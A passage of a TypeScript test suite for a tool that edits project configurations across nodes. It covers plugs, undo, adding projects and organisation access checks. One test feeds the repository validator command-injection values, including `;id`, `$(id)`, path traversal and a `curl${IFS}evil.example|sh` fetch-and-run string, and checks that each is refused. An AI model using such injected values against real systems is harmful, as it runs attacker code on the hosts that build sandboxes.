  assert.deepEqual(toolsOf(s.config, 'shop'), ['monitoring', 'orders', 'tracker']);
  assert.deepEqual(s.history.map((l) => [l.ask, l.on, l.before, l.after]), [
    ['a-1', 'node', null, TRACKER],
    ['a-2', 'project:shop', ['monitoring', 'orders'], ['monitoring', 'orders', 'tracker']],
  ]);
  assert.doesNotThrow(() => loads(s.config));
  // Without the definition before it, the plug alone does not fit.
  refused({ plug: 'tracker' }, project('shop'), SERVER, [], at('server'), /is not one of `server`'s tools/);
});

test("apply: 'A name the loader refuses' — a definition named `a/b` reaches the loader, which refuses it with its own message", () => {
  const bad: ToolDefinition = { ...TRACKER, name: 'server/tracker' };
  let s: State = { config: SERVER, history: [] };
  s = step(s, { define: bad }, NODE, at('server'));
  s = step(s, { plug: bad.name }, project('shop'), at('server'));
  assert.throws(() => loads(s.config), /: tools\[2\]: "name" must be letters, digits, - and _, got "server\/tracker"$/);
});

test("apply: 'From the command line' — `unplug tool:notes from project:caldora` leaves caldora without notes", () => {
  const typed = parseChange('unplug tool:notes from project:caldora') as ChangeText;
  const s = step({ config: LAPTOP, history: [] }, typed.edit, typed.project!, at('laptop'));
  assert.deepEqual(toolsOf(s.config, 'caldora'), ['server/monitoring']);
  assert.deepEqual(s.history, [{ at: '2026-12-10T09:00:00Z', ask: 'a-1', on: 'project:caldora', edit: { unplug: 'notes' }, before: ['notes', 'server/monitoring'], after: ['server/monitoring'] }]);
});

test("apply: 'Undone' — laptop/notes plugged into shop, then undone: shop has monitoring and orders again, and two lines", () => {
  let s: State = { config: SERVER, history: [] };
  s = step(s, { plug: 'laptop/notes' }, project('shop'), at('server', { catalogue: [{ name: 'notes' }] }));
  assert.deepEqual(toolsOf(s.config, 'shop'), ['monitoring', 'orders', 'laptop/notes']);
  assert.deepEqual(loads(s.config).projects.find((p) => p.slug === 'shop')?.tools, ['monitoring', 'orders', 'laptop/notes']);
  s = step(s, { undo: true }, project('shop'), at('server'));
  assert.deepEqual(toolsOf(s.config, 'shop'), ['monitoring', 'orders']);
  assert.equal(JSON.stringify(s.config), JSON.stringify(SERVER), 'the file as it was');
  assert.deepEqual(s.history.map((l) => [l.on, l.edit, l.before, l.after]), [
    ['project:shop', { plug: 'laptop/notes' }, ['monitoring', 'orders'], ['monitoring', 'orders', 'laptop/notes']],
    ['project:shop', { undo: true }, ['monitoring', 'orders', 'laptop/notes'], ['monitoring', 'orders']],
  ]);
});

test("apply: 'Undo an undo' — a second undo redoes what the first undid", () => {
  let s: State = { config: SERVER, history: [] };
  s = step(s, { plug: 'laptop/notes' }, project('shop'), at('server', { catalogue: [{ name: 'notes' }] }));
  const plugged = toolsOf(s.config, 'shop');
  s = step(s, { undo: true }, project('shop'), at('server'));
  s = step(s, { undo: true }, project('shop'), at('server'));
  assert.deepEqual(toolsOf(s.config, 'shop'), plugged);
  s = step(s, { undo: true }, project('shop'), at('server'));
  assert.deepEqual(toolsOf(s.config, 'shop'), ['monitoring', 'orders']);
  assert.equal(s.history.length, 4);
});

test("apply: 'A tool defined with its plug' — undo of shop takes tracker out of shop and leaves it defined on server", () => {
  let s: State = { config: SERVER, history: [] };
  s = step(s, { define: TRACKER }, NODE, at('server'));
  s = step(s, { plug: 'tracker' }, project('shop'), at('server'));
  s = step(s, { undo: true }, project('shop'), at('server'));
  assert.deepEqual(toolsOf(s.config, 'shop'), ['monitoring', 'orders']);
  assert.deepEqual(s.config.tools?.map((t) => t.name), ['monitoring', 'orders', 'tracker']);
  assert.ok(!s.config.projects.some((p) => p.tools?.includes('tracker')), 'plugged in nowhere');
  assert.doesNotThrow(() => loads(s.config));
  // A second undo of shop redoes the plug; the definition's line is the node's and is never undone.
  s = step(s, { undo: true }, project('shop'), at('server'));
  assert.deepEqual(toolsOf(s.config, 'shop'), ['monitoring', 'orders', 'tracker']);
});

test('apply: tools left empty are written as no field, so the undo of a first plug gives back the file as it was', () => {
  let s: State = { config: SERVER, history: [] };
  s = step(s, { plug: 'orders' }, project('ops'), at('server'));
  assert.deepEqual(Object.keys(s.config.projects[1]!), ['slug', 'repos', 'gitFlow', 'tools']);
  s = step(s, { undo: true }, project('ops'), at('server'));
  assert.equal(JSON.stringify(s.config), JSON.stringify(SERVER));
  assert.deepEqual(s.history.at(-1)?.after, []);
  s = step(s, { undo: true }, project('ops'), at('server')); // redo
  s = step(s, { unplug: 'orders' }, project('ops'), at('server'));
  assert.equal('tools' in s.config.projects[1]!, false);
  assert.doesNotThrow(() => loads(s.config));
});

test('apply throws on an edit that cannot be applied: fits comes first', () => {
  assert.throws(() => apply({ plug: 'notes' }, project('nowhere'), LAPTOP, []), /no project project:nowhere/);
  assert.throws(() => apply({ undo: true }, project('ops'), LAPTOP, []), /has no change to undo/);
});

// ── 1.5 add (design D15) ─────────────────────────────────────────────────────────────────────────

/** `vm` before anything is added: a local project, so the file loads with or without clientsite, and its own `tracker`. */
const FRESH_VM: ConfigJson = { projects: [{ slug: 'ops', repos: ['owen-example/vm-ops'] }], tools: [TRACKER] };
/** Owen on `vm`: it holds Bluefin, has no sandbox of clientsite, and `server` answers that it opens `monitoring` to Bluefin. */
const onVm = (more: Partial<FitsContext> = {}): FitsContext =>
  at('vm', { held: ['bluefin'], sandboxes: ['ops'], catalogues: { server: [{ name: 'monitoring' }] }, ...more });
/** Owen on `laptop`, which holds both organisations. */
const onLaptop = (more: Partial<FitsContext> = {}): FitsContext => at('laptop', { held: ['bluefin', 'harbor'], sandboxes: ['caldora', 'harborsite', 'ops'], ...more });
/** Mira's ask on `laptop` from `server`, in Bluefin's name: a rule there lets Bluefin's operators change `node`. */
const fromServer = (more: Partial<FitsContext> = {}): FitsContext => onLaptop({ from: 'server', org: 'bluefin', ...more });

const add = (a: Partial<AddProject> = {}): ConfigEdit => ({ add: { slug: 'clientsite', repos: ['bluefin/clientsite'], ...a } });
/** `aven add project:clientsite in context:bluefin repo:bluefin/clientsite plug tool:server/monitoring`. */
const ADD_CLIENTSITE = add({ organisation: 'bluefin', plug: ['server/monitoring'] });
/** clientsite as that add writes it. */
const CLIENTSITE: ProjectJson = { slug: 'clientsite', repos: ['bluefin/clientsite'], organisation: 'bluefin', tools: ['server/monitoring'] };
const why = (f: Fit): string => (f.ok ? '' : f.why);

test('the text form: an add round-trips, on this node or another, with its context, its repositories and its plugs', () => {
  const texts: [string, ChangeText][] = [
    ['add project:clientsite repo:bluefin/clientsite', { edit: add(), project: project('clientsite') }],
    ['add project:vm/clientsite in context:bluefin repo:bluefin/clientsite plug tool:server/monitoring', { edit: ADD_CLIENTSITE, project: project('clientsite', 'vm') }],
    [
      'add project:clientsite in context:bluefin repo:bluefin/clientsite repo:bitbucket.org/bluefin/clientsite-theme plug tool:tracker plug tool:server/monitoring',
      { edit: add({ organisation: 'bluefin', repos: ['bluefin/clientsite', 'bitbucket.org/bluefin/clientsite-theme'], plug: ['tracker', 'server/monitoring'] }), project: project('clientsite') },
    ],
    ['add project:shop repo:Bluefin/shop plug tool:memory-caldora', { edit: add({ slug: 'shop', repos: ['Bluefin/shop'], plug: ['memory-caldora'] }), project: project('shop') }],
  ];
  for (const [text, change] of texts) {
    assert.deepEqual(parseChange(text), change, text);
    assert.equal(formatChange(change), text);
    assert.deepEqual(parseChange(formatChange(change)), change);
  }
  assert.deepEqual(parseChange('  add  project:vm/clientsite\n in   context:bluefin repo:bluefin/clientsite  plug   tool:server/monitoring '), texts[1]![1]);
  // The undo of an add is typed as the project's own undo; `undoAsk` makes it the node's again.
  assert.equal(formatChange({ edit: { undo: true, project: 'clientsite' } }), 'undo project:clientsite');
  assert.equal(formatChange({ edit: { undo: true, project: 'clientsite' }, project: project('clientsite', 'vm') }), 'undo project:vm/clientsite');
});

test('the text form: a malformed add names what is wrong', () => {
  const bad: [string, RegExp][] = [
    ['add', /^`add` needs a project\. An add reads `add project:\[<node>\/\]<slug> \[in context:<org>\] repo:<repo>/],
    ['add context:bluefin', /^`context:bluefin` is not a project/],
    ['add project:clientsite', /^`add` needs a repository: `repo:<owner>\/<name>`\./],
    ['add project:Client Site repo:bluefin/clientsite', /^`Site` is not a repository: `repo:<owner>\/<name>`\./],
    ['add project:clientsite in', /^`in` needs a context: `in context:<org>`\.$/],
    ['add project:clientsite in bluefin repo:bluefin/clientsite', /^`bluefin` is not a context: `in context:<org>`\.$/],
    ['add project:clientsite in context:slack repo:bluefin/clientsite', /^`slack` cannot name an organisation: the word is taken\.$/],
    ['add project:clientsite in context:server/bluefin repo:bluefin/clientsite', /^`context:server\/bluefin`: an add names its organisation as `context:<org>`; the node is the one `project:<node>\/<slug>` names\.$/],
    ['add project:clientsite repo:', /^`repo:` names no repository/],
    ['add project:clientsite repo:bluefin/clientsite repo:', /^`repo:` names no repository/],
    ['add project:clientsite repo:bluefin/clientsite plug', /^`plug` needs a tool: `plug tool:<name>`\.$/],
    ['add project:clientsite repo:bluefin/clientsite plug notes', /^`notes` is not a tool/],
    ['add project:clientsite repo:bluefin/clientsite plug tool:no.tes', /a tool's name is letters, digits, - and _\./],
    ['add project:clientsite repo:bluefin/clientsite plug tool:server/monitoring repo:bluefin/theme', /^`repo:bluefin\/theme` is more than an add says\./],
    ['add project:clientsite repo:bluefin/clientsite in context:bluefin', /^`in context:bluefin` is more than an add says\./],
    ['add project:clientsite repo:bluefin/clientsite into project:shop', /^`into project:shop` is more than an add says\./],
  ];
  for (const [text, re] of bad) {
    const r = parseChange(text);
    assert.ok('error' in r, `${JSON.stringify(text)} parsed`);
    assert.match(r.error, re, JSON.stringify(text));
  }
});

test("fits: 'A slug the node cannot take' — caldora, which laptop has, and `Client Site`, which is no slug, are refused, each saying why", () => {
  assert.deepEqual(fits(add({ slug: 'caldora' }), NODE, LAPTOP, [], onLaptop()), { ok: false, why: '`laptop` already has a project `caldora`: choose another slug' });
  assert.deepEqual(fits(add({ slug: 'Client Site' }), NODE, LAPTOP, [], onLaptop()), {
    ok: false,
    why: "`Client Site` is not a slug: a project's slug is 1 to 63 of a-z, 0-9 and -, the first a letter or a digit",
  });
  for (const slug of ['ClientSite', '-site', 'client_site', 'client.site', 'client/site', '', 'a'.repeat(64), 'café']) {
    refused(add({ slug }), NODE, LAPTOP, [], onLaptop(), /` is not a slug: a project's slug is 1 to 63 of a-z/);
  }
  // The agent's tool passes what it was given: an add without a slug is refused, not thrown on.
  refused({ add: { repos: ['bluefin/clientsite'] } as unknown as AddProject }, NODE, LAPTOP, [], onLaptop(), /^`undefined` is not a slug/);
  for (const slug of ['clientsite', 'a', '0-site', 'client-site-2', 'a'.repeat(63)]) assert.deepEqual(fits(add({ slug }), NODE, LAPTOP, [], onLaptop()), { ok: true }, slug);
});

test("fits: 'A name that still has a sandbox here' — clientsite, out of vm's files and its sandbox still in state.json, is refused: choose another slug", () => {
  assert.deepEqual(fits(ADD_CLIENTSITE, NODE, FRESH_VM, [], onVm({ sandboxes: ['ops', 'clientsite'] })), {
    ok: false,
    why: '`vm` still has a sandbox of the name `clientsite`: choose another slug, or the new project would get what that sandbox holds',
  });
  assert.deepEqual(fits(ADD_CLIENTSITE, NODE, FRESH_VM, [], onVm()), { ok: true });
});

test("fits: 'A slug another organisation has' — Mira's add of harborsite from server, in Bluefin's name, is not available on laptop, naming nothing", () => {
  assert.deepEqual(fits(add({ slug: 'harborsite', organisation: 'bluefin' }), NODE, LAPTOP, [], fromServer()), { ok: false, why: 'the slug `harborsite` is not available on `laptop`' });
  // The same words whatever holds the slug: Bluefin's own project, a local one, a sandbox left behind; in any
  // context the ask may name. Nothing tells a project, an organisation or a sandbox.
  const cases: [string, ConfigEdit, FitsContext][] = [
    ['harborsite', add({ slug: 'harborsite' }), fromServer()],
    ['caldora', add({ slug: 'caldora', organisation: 'bluefin' }), fromServer()],
    ['ops', add({ slug: 'ops' }), fromServer()],
    ['oldsite', add({ slug: 'oldsite' }), fromServer({ sandboxes: ['oldsite'] })],
  ];
  for (const [slug, edit, ctx] of cases) {
    const f = fits(edit, NODE, LAPTOP, [], ctx);
    assert.deepEqual(f, { ok: false, why: `the slug \`${slug}\` is not available on \`laptop\`` }, slug);
    assert.doesNotMatch(why(f), /harbor\b|bluefin|project|sandbox/);
  }
  // On laptop itself Owen is told what holds it.
  refused(add({ slug: 'harborsite' }), NODE, LAPTOP, [], onLaptop(), /^`laptop` already has a project `harborsite`/);
  refused(add({ slug: 'oldsite' }), NODE, LAPTOP, [], onLaptop({ sandboxes: ['oldsite'] }), /^`laptop` still has a sandbox of the name `oldsite`/);
});

test("fits: 'Not in another organisation's context' — Mira's add of clientsite from server, in Bluefin's name, in context:harbor is refused", () => {
  assert.deepEqual(fits(add({ organisation: 'harbor' }), NODE, LAPTOP, [], fromServer()), {
    ok: false,
    why: "an ask from another node made in bluefin's name adds a project of bluefin, not of `harbor`",
  });
  // Bluefin's own context fits; an add naming none is judged as one of Bluefin (own-organisation: never in none from afar).
  for (const organisation of ['bluefin', undefined]) assert.deepEqual(fits(add({ organisation }), NODE, LAPTOP, [], fromServer()), { ok: true }, String(organisation));
  // An ask in no organisation's name (a pinned peer) adds only a project of none.
  refused(add({ organisation: 'bluefin' }), NODE, LAPTOP, [], fromServer({ org: undefined }), /^an ask from another node made in no organisation's name adds only a project of none, not of `bluefin`$/);
  assert.deepEqual(fits(add(), NODE, LAPTOP, [], fromServer({ org: undefined })), { ok: true });
  // On laptop itself Owen adds to either context it holds.
  for (const organisation of ['bluefin', 'harbor']) assert.deepEqual(fits(add({ organisation }), NODE, LAPTOP, [], onLaptop()), { ok: true }, organisation);
});

test('fits refuses: an organisation the node does not hold', () => {
  refused(add({ organisation: 'harbor' }), NODE, FRESH_VM, [], onVm(), /^`vm` holds no organisation `harbor`: a project goes into the context of an organisation its node joined$/);
  refused(add({ organisation: 'bluefin' }), NODE, FRESH_VM, [], onVm({ held: undefined }), /^`vm` holds no organisation `bluefin`/);
  // Asked from another node in that organisation's name, too.
  refused(add({ organisation: 'harbor' }), NODE, FRESH_VM, [], onVm({ from: 'laptop', org: 'harbor' }), /^`vm` holds no organisation `harbor`/);
});

test('fits refuses: a definition in an add — a new tool is defined with its plug once the project exists', () => {
  refused(add({ plug: [TRACKER as unknown as string] }), NODE, FRESH_VM, [], onVm(),
    /^an add plugs in only a tool `vm` already defines, or one another node opens to the organisation: a new tool is defined with its plug \(`plug \{…\} into project:<slug>`\) once the project exists$/);
  // Typed, it is refused before any node reads it.
  const typed = parseChange(`add project:clientsite repo:bluefin/clientsite plug ${JSON.stringify(TRACKER)}`);
  assert.ok('error' in typed);
  assert.match(typed.error, /^An add plugs in only a tool its node already defines, or one another node opens to the organisation/);
});

test("fits refuses: each plug that `plug` refuses, against vm's configuration with clientsite in it", () => {
  const plugs = (plug: string[], organisation: string | undefined, ctx: FitsContext): Fit => fits(add({ organisation, plug }), NODE, FRESH_VM, [], ctx);
  // vm's own tool, clientsite's own memory and a local project's, and server's opened tool: each fits.
  assert.deepEqual(plugs(['tracker', 'memory-clientsite', 'memory-ops', 'server/monitoring'], 'bluefin', onVm()), { ok: true });
  assert.deepEqual(plugs(['tracker', 'memory-ops'], undefined, onVm()), { ok: true });
  // Two holders, each with its own answer.
  assert.deepEqual(plugs(['server/monitoring', 'laptop/notes'], 'bluefin', onVm({ catalogues: { server: [{ name: 'monitoring' }], laptop: [{ name: 'notes' }] } })), { ok: true });
  const refusals: [string[], string | undefined, FitsContext, RegExp][] = [
    [['notes'], 'bluefin', onVm(), /^`notes` is not one of `vm`'s tools/],
    [['vm/tracker'], 'bluefin', onVm(), /^`vm\/tracker` names this node: plug in its own tool as `tracker`$/],
    [['server/monitoring'], undefined, onVm(), /^`clientsite` belongs to no organisation, and only a project of an organisation plugs in another node's tool$/],
    [['server/monitoring'], 'bluefin', onVm({ catalogues: undefined }), /^`server` did not answer whether it opens `monitoring` to bluefin/],
    [['server/orders'], 'bluefin', onVm(), /^`clientsite` cannot have `server\/orders`: `server` does not open `orders` to bluefin$/],
    // One holder's answer is not another's.
    [['server/monitoring', 'laptop/notes'], 'bluefin', onVm(), /^`laptop` did not answer whether it opens `notes` to bluefin/],
    [['tracker', 'tracker'], 'bluefin', onVm(), /^`tracker` is already plugged into `clientsite`$/],
  ];
  for (const [plug, organisation, ctx, re] of refusals) {
    const f = plugs(plug, organisation, ctx);
    assert.equal(f.ok, false, `${plug.join(', ')} fits`);
    assert.match(why(f), re, plug.join(', '));
  }
  // Another organisation's memory, word for word as a tool the node does not have.
  refused(add({ organisation: 'bluefin', plug: ['memory-harborsite'] }), NODE, LAPTOP, [], onLaptop(), /^`memory-harborsite` is not one of `laptop`'s tools/);
  assert.deepEqual(fits(add({ organisation: 'bluefin', plug: ['memory-caldora'] }), NODE, LAPTOP, [], onLaptop()), { ok: true });
});

test('fits refuses: an add on anything but the node, or without its repositories; it is never decided without the sandboxes', () => {
  refused(ADD_CLIENTSITE, project('clientsite'), FRESH_VM, [], onVm(), /^a project is added by a change of `node`, not of `project:clientsite`$/);
  refused(ADD_CLIENTSITE, { kind: 'context', name: 'bluefin' }, FRESH_VM, [], onVm(), /^a project is added by a change of `node`, not of `context:bluefin`$/);
  refused(ADD_CLIENTSITE, { kind: 'node', name: '', node: 'server' }, FRESH_VM, [], onVm(), /^`server` decides the changes of its own configuration, not `vm`$/);
  assert.deepEqual(fits(ADD_CLIENTSITE, { kind: 'node', name: '', node: 'vm' }, FRESH_VM, [], onVm()), { ok: true });
  for (const repos of [[], [''], [7], undefined]) {
    refused(add({ repos: repos as string[] }), NODE, FRESH_VM, [], onVm(), /^an add names its repositories, one at least: `repo:<owner>\/<name>`$/);
  }
  assert.throws(() => fits(ADD_CLIENTSITE, NODE, FRESH_VM, [], onVm({ sandboxes: undefined })), /needs the slugs state\.json has a sandbox for/);
});

test('fits refuses: a repository that is more than `<owner>/<name>` or `bitbucket.org/<workspace>/<name>`, naming it', () => {
  // Each would load (the loader judges the host and the checkout directory only), and each goes unquoted into
  // the sandbox's shell at the first session: a command, a path, or no owner at all.
  for (const repo of [
    'bluefin/site;id', 'bluefin/$(id)', 'bluefin/`id`', 'bluefin/a b', 'bluefin/site\nrm', 'bluefin/site|sh', 'bluefin/site&&id',
    'bluefin/..', 'bluefin/.', '..', '.', 'foo', '-o/x', 'bluefin/', '/site', 'bluefin//site', 'blue.fin/site', 'bluefin/site/extra',
    'bitbucket.org/../site', 'bitbucket.org/bluefin/..', 'bitbucket.org/site', 'https://github.com/bluefin/site', 'user:pw@evil.example/x',
  ]) {
    assert.deepEqual(fits(add({ repos: ['bluefin/clientsite', repo] }), NODE, FRESH_VM, [], onVm()), {
      ok: false,
      why: `\`${repo}\` is not a repository: \`<owner>/<name>\` or \`bitbucket.org/<workspace>/<name>\`, of letters, digits, \`.\`, \`-\` and \`_\``,
    }, JSON.stringify(repo));
  }
  // Typed, white space splits words, so the shell's own characters are what reaches `fits`.
  const typed = parseChange('add project:clientsite repo:bluefin/site;curl${IFS}evil.example|sh') as ChangeText;
  refused(typed.edit, NODE, FRESH_VM, [], onVm(), /^`bluefin\/site;curl\$\{IFS\}evil\.example\|sh` is not a repository: /);
  // Every name GitHub and Bitbucket give fits, a dot-file repository and a digit-first owner too.
  for (const repo of ['bluefin/clientsite', 'Bluefin/Client.Site_2-theme', 'bluefin/.github', '0wen-example/x', 'bitbucket.org/ws/repo', 'bitbucket.org/blue.fin_ws/site.theme']) {
    const edit = add({ repos: [repo] });
    assert.deepEqual(fits(edit, NODE, FRESH_VM, [], onVm()), { ok: true }, repo);
    // A Bitbucket repository loads only with the installation's credential (D5): a fictional one here.
    const file = JSON.stringify(apply(edit, NODE, FRESH_VM, []).config, null, 2) + '\n';
    assert.doesNotThrow(() => parseRegistry(file, '/nowhere/projects.config.json', { ...ENV, BITBUCKET_TOKEN: 'bb-token' }), repo);
  }
});

test("fits: a project's memory from another node — an ask in Bluefin's name reaches none of Harbor's, not even through a project of none", () => {
  // Word for word as a tool laptop does not have, so the answer tells nothing of Harbor's project.
  const unknown = why(fits(add({ plug: ['memory-nowhere'] }), NODE, LAPTOP, [], fromServer())).replace('memory-nowhere', '<tool>');
  assert.match(unknown, /^`<tool>` is not one of `laptop`'s tools: /);
  // An add of a project of none, whose repositories the ask chose, and a plug into laptop's local ops.
  const viaAdd = fits(add({ slug: 'probe', repos: ['mira-example/probe'], plug: ['memory-harborsite'] }), NODE, LAPTOP, [], fromServer());
  const viaPlug = fits({ plug: 'memory-harborsite' }, project('ops'), LAPTOP, [], fromServer());
  for (const f of [viaAdd, viaPlug]) assert.equal(why(f).replace('memory-harborsite', '<tool>'), unknown);
  // In no organisation's name, an organisation's memory is out of reach too.
  assert.equal(fits({ plug: 'memory-harborsite' }, project('ops'), LAPTOP, [], fromServer({ org: undefined })).ok, false);
  // Bluefin's own memory, and a local project's, the ask reaches; on laptop itself Owen plugs Harbor's into ops.
  for (const entry of ['memory-caldora', 'memory-ops']) {
    assert.deepEqual(fits(add({ slug: 'probe', repos: ['mira-example/probe'], plug: [entry] }), NODE, LAPTOP, [], fromServer()), { ok: true }, entry);
    assert.deepEqual(fits({ plug: entry }, project('ops'), LAPTOP, [], fromServer()), { ok: true }, `${entry} into ops`);
  }
  assert.deepEqual(fits({ plug: 'memory-ops' }, project('ops'), LAPTOP, [], fromServer({ org: undefined })), { ok: true });
  assert.deepEqual(fits({ plug: 'memory-harborsite' }, project('ops'), LAPTOP, [], onLaptop()), { ok: true });
  // own-organisation: where laptop's own organisation is Harbor, ops (no field) is Harbor's at run time, so its memory is
  // out of reach of an ask in Bluefin's name; where it is Bluefin's, within it. On laptop itself the load's check alone.
  assert.equal(why(fits({ plug: 'memory-ops' }, project('caldora'), LAPTOP, [], fromServer({ own: 'harbor' }))).replace('memory-ops', '<tool>'), unknown);
  assert.deepEqual(fits({ plug: 'memory-ops' }, project('caldora'), LAPTOP, [], fromServer({ own: 'bluefin' })), { ok: true });
  assert.deepEqual(fits({ plug: 'memory-ops' }, project('caldora'), LAPTOP, [], onLaptop({ own: 'harbor' })), { ok: true });
});

test('own-organisation: a pinned peer\'s ask (from afar, in no organisation) changes nothing after a switch — the own organisation reads as none for plug and undo; its add is refused rather than landing in the own organisation', () => {
  const pinned = (o: { own?: string } = {}) => fromServer({ org: undefined, ...o });
  // Plug: ops (no field) is Harbor's at run time where Harbor is the own organisation; to the pinned peer it reads as none, as before.
  assert.deepEqual(fits({ plug: 'memory-ops' }, project('ops'), LAPTOP, [], pinned({ own: 'harbor' })), { ok: true });
  // Add: without an own organisation as before; with one, refused.
  assert.deepEqual(fits(add({ slug: 'probe', repos: ['mira-example/probe'] }), NODE, LAPTOP, [], pinned()), { ok: true });
  assert.match(why(fits(add({ slug: 'probe', repos: ['mira-example/probe'] }), NODE, LAPTOP, [], pinned({ own: 'harbor' }))), /an add from another installation is made in an organisation both hold/);
});

test('inAsksOrganisation: an add from afar naming no context is made in the ask\'s organisation; on the node itself, one naming a context, or another edit, as it is', () => {
  assert.deepEqual(inAsksOrganisation(add(), true, 'bluefin'), add({ organisation: 'bluefin' }));
  assert.deepEqual(inAsksOrganisation(add(), true, undefined), add(), 'in no organisation\'s name: of none');
  assert.deepEqual(inAsksOrganisation(add(), false, 'bluefin'), add());
  assert.deepEqual(inAsksOrganisation(add({ organisation: 'harbor' }), true, 'bluefin'), add({ organisation: 'harbor' }), 'fits refuses that one');
  assert.deepEqual(inAsksOrganisation({ plug: 'notes' }, true, 'bluefin'), { plug: 'notes' });
});

test('fits refuses: a slug the node has, or has a sandbox for, in another case — on a filesystem that ignores case they share one directory', () => {
  const config: ConfigJson = { ...LAPTOP, projects: [...LAPTOP.projects, { slug: 'Shop', repos: ['Bluefin/shop'] }] };
  assert.doesNotThrow(() => loads(config), 'the loader takes a hand-written `Shop`');
  assert.deepEqual(fits(add({ slug: 'shop' }), NODE, config, [], onLaptop()), { ok: false, why: '`laptop` already has a project `Shop`: choose another slug' });
  assert.deepEqual(fits(add({ slug: 'shop' }), NODE, LAPTOP, [], onLaptop({ sandboxes: ['Shop'] })), {
    ok: false,
    why: '`laptop` still has a sandbox of the name `Shop`: choose another slug, or the new project would get what that sandbox holds',
  });
  // From another node, only not available.
  for (const [c, ctx] of [[config, fromServer()], [LAPTOP, fromServer({ sandboxes: ['Shop'] })]] as const) {
    assert.deepEqual(fits(add({ slug: 'shop' }), NODE, c, [], ctx), { ok: false, why: 'the slug `shop` is not available on `laptop`' });
  }
});

test("apply: 'On the new machine' — Owen's add on vm writes clientsite with its repository, Bluefin and server/monitoring, every other field absent, and the loader takes it", () => {
  const typed = parseChange('add project:clientsite in context:bluefin repo:bluefin/clientsite plug tool:server/monitoring') as ChangeText;
  const before = JSON.stringify(FRESH_VM);
  const s = step({ config: FRESH_VM, history: [] }, typed.edit, NODE, onVm());
  const written = s.config.projects.at(-1)!;
  assert.deepEqual(Object.entries(written), Object.entries(CLIENTSITE), 'the slug, the repositories, the organisation and the tools, in that order, and no other field');
  assert.equal(JSON.stringify({ ...s.config, projects: s.config.projects.slice(0, -1) }), before, 'nothing else changed');
  assert.equal(JSON.stringify(FRESH_VM), before, 'apply changed its input');
  // The loader takes the file, and leaves every other field to its default: nothing it reads is set.
  assert.deepEqual(loads(s.config).projects.find((p) => p.slug === 'clientsite'), CLIENTSITE);
  // Without a context and a plug: the slug and the repositories alone; an empty plug list writes no `tools`.
  for (const edit of [add(), add({ plug: [] })]) {
    const bare = apply(edit, NODE, FRESH_VM, []).config;
    assert.deepEqual(Object.entries(bare.projects.at(-1)!), [['slug', 'clientsite'], ['repos', ['bluefin/clientsite']]]);
    assert.doesNotThrow(() => loads(bare));
  }
  // On laptop, beside every kind of project: the loader takes that too.
  assert.doesNotThrow(() => loads(apply(add({ organisation: 'harbor', plug: ['notes', 'memory-harborsite'] }), NODE, LAPTOP, []).config));
});

test("apply: 'An added project' — one line on `node` that names clientsite, with no project before and the project after: the plug is part of the add", () => {
  const s = step({ config: FRESH_VM, history: [] }, ADD_CLIENTSITE, NODE, onVm());
  assert.deepEqual(s.history, [{ at: '2026-12-10T09:00:00Z', ask: 'a-1', on: 'node', project: 'clientsite', edit: ADD_CLIENTSITE, before: null, after: CLIENTSITE }]);
  // As D6 writes it.
  const { at: _at, ask: _ask, ...line } = s.history[0]!;
  assert.equal(JSON.stringify(line), JSON.stringify({ on: 'node', project: 'clientsite', edit: ADD_CLIENTSITE, before: null, after: CLIENTSITE }));
  // The edit and the file share nothing: the line's `edit` is not changed by a later change of the file.
  assert.notEqual(s.config.projects.at(-1)!.repos, (ADD_CLIENTSITE as { add: AddProject }).add.repos);
});

// ── 1.6 the undo of an add (design D17) ──────────────────────────────────────────────────────────

/** clientsite added to vm by Owen, as D17's scenarios begin: nobody has written in its conversation. */
const added = (edit: ConfigEdit = ADD_CLIENTSITE): State => step({ config: FRESH_VM, history: [] }, edit, NODE, onVm());
const UNDO_ADD: ConfigEdit = { undo: true, project: 'clientsite' };

test("fits: 'Before it has a sandbox' — Owen's `undo project:clientsite` on vm takes clientsite out, and the history holds the add and the undo", () => {
  let s = added();
  const typed = parseChange('undo project:clientsite') as ChangeText;
  const ask = undoAsk(typed.project!, s.history);
  assert.deepEqual(ask, { on: NODE, edit: UNDO_ADD });
  s = step(s, ask.edit, ask.on, onVm());
  assert.equal(JSON.stringify(s.config), JSON.stringify(FRESH_VM), 'the file as it was before the add');
  assert.deepEqual(s.history.map((l) => [l.on, l.project, l.edit, l.before, l.after]), [
    ['node', 'clientsite', ADD_CLIENTSITE, null, CLIENTSITE],
    ['node', 'clientsite', UNDO_ADD, CLIENTSITE, null],
  ]);
  assert.doesNotThrow(() => loads(s.config));
});

test("fits: 'Only a person's own client used it' — Nora's coding agent's session built no sandbox, so the undo takes clientsite out", () => {
  // `mcp:nora@bluefin.example:clientsite` is kept in the record alone, which `fits` does not read: what counts is
  // the sandboxes state.json has, and they are ops's alone.
  let s = added();
  const ask = undoAsk(project('clientsite'), s.history);
  assert.deepEqual(fits(ask.edit, ask.on, s.config, s.history, onVm({ sandboxes: ['ops'] })), { ok: true });
  s = step(s, ask.edit, ask.on, onVm({ sandboxes: ['ops'] }));
  assert.equal(s.config.projects.some((p) => p.slug === 'clientsite'), false);
});

test("fits: 'Once it has a sandbox' — after Sam's message built clientsite's sandbox, Owen's undo is refused: removing it is the work of vm's operators in the files", () => {
  const s = added();
  const ask = undoAsk(project('clientsite'), s.history);
  assert.deepEqual(fits(ask.edit, ask.on, s.config, s.history, onVm({ sandboxes: ['ops', 'clientsite'] })), {
    ok: false,
    why: "`vm` has built the sandbox of `clientsite`, and what a sandbox holds cannot be brought back: removing `clientsite` is the work of `vm`'s operators in the files",
  });
  assert.throws(() => fits(ask.edit, ask.on, s.config, s.history, onVm({ sandboxes: undefined })), /needs the slugs state\.json has a sandbox for/);
});

test("fits: 'Not another organisation's project' — Mira, from server in Bluefin's name, cannot undo Owen's add of Harbor's harborsite: laptop answers as for a project it does not have", () => {
  const before: ConfigJson = { ...LAPTOP, projects: LAPTOP.projects.filter((p) => p.slug !== 'harborsite') };
  const s = step({ config: before, history: [] }, add({ slug: 'harborsite', organisation: 'harbor', repos: ['Harbor/site'] }), NODE, onLaptop({ sandboxes: ['caldora'] }));
  const ask = undoAsk(project('harborsite'), s.history);
  assert.deepEqual(ask, { on: NODE, edit: { undo: true, project: 'harborsite' } });
  const theirs = fits(ask.edit, ask.on, s.config, s.history, fromServer({ sandboxes: ['caldora'] }));
  // A slug laptop never had, typed the same way, takes the project's route (no line names it): the same words.
  const n = undoAsk(project('nowhere'), s.history);
  assert.deepEqual(n, { on: project('nowhere'), edit: { undo: true } });
  const none = fits(n.edit, n.on, s.config, s.history, fromServer({ sandboxes: ['caldora'] }));
  assert.deepEqual(theirs, { ok: false, why: '`laptop` has no project `harborsite`' });
